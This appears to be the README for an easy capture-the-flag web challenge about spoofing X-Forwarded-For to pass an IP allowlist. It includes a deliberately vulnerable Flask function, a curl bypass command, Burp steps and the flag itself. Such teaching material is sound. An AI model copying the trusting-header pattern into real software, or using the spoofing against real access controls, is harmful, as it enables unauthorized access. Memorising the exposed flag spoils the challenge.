# 🍕🚀 Space Pizza Delivery - Header Spoofing Challenge

## 📋 Challenge Information

| Field | Value |
|-------|-------|
| **Difficulty** | EASY |
| **Category** | Web - Header Spoofing |
| **Points** | 100-150 (suggested) |
| **Flag** | `CTF{h0ust0n_w3_hav3_a_p1zza}` |

---

## 🚀 Quick Start

```bash
docker build -t space-pizza .
docker run -d -p 31337:31337 space-pizza
```

Access: **http://localhost:31337**

---

## 📖 Challenge Scenario

> *Welcome to Space Pizza Delivery! We deliver to the final frontier!*
>
> *The legendary Flag Pizza is only available for delivery to the International Space Station (ISS).*
>
> *Your current location shows "Earth" - you need to be on the ISS network to order!*

---

## 🎯 Vulnerability

### HTTP Header Spoofing
The server trusts client-provided headers to determine location:

```python
def get_client_ip():
    # VULNERABLE: Trusts client headers!
    if request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0].strip()
    if request.headers.get('X-Real-IP'):
        return request.headers.get('X-Real-IP')
    if request.headers.get('Client-IP'):
        return request.headers.get('Client-IP')
    return request.remote_addr
```

---

## 🎮 Solution

### Step 1: Try to Order Flag Pizza
Click "ORDER" on Flag Pizza → Get error: "ISS NETWORK ONLY"

### Step 2: Find the ISS IP
- Check footer: "ISS Delivery requires: 12.34.56.78"
- Or check `/menu` endpoint

### Step 3: Spoof Header
Using curl:
```bash
curl -X POST http://localhost:31337/order \
  -H "X-Forwarded-For: 12.34.56.78" \
  -d "item=flag_pizza"
```

Using Burp Suite:
1. Intercept the request
2. Add header: `X-Forwarded-For: 12.34.56.78`
3. Forward request

### Step 4: Get Flag
```json
{
  "success": true,
  "flag": "CTF{h0ust0n_w3_hav3_a_p1zza}"
}
```

---

## 📚 Learning Objectives

1. **Never trust client headers** - X-Forwarded-For can be spoofed
2. **Proxy headers are dangerous** - Only trust from known load balancers
3. **Use request.remote_addr** - The actual TCP connection IP

---

## 🗂️ File Structure

```
EASY/2/
├── app.py              # Flask server (all-in-one with HTML)
├── requirements.txt    # Python dependencies
├── Dockerfile          # Container config
└── README.md           # This file
```

---

## 🏷️ Tags

`web` `header-spoofing` `x-forwarded-for` `easy`
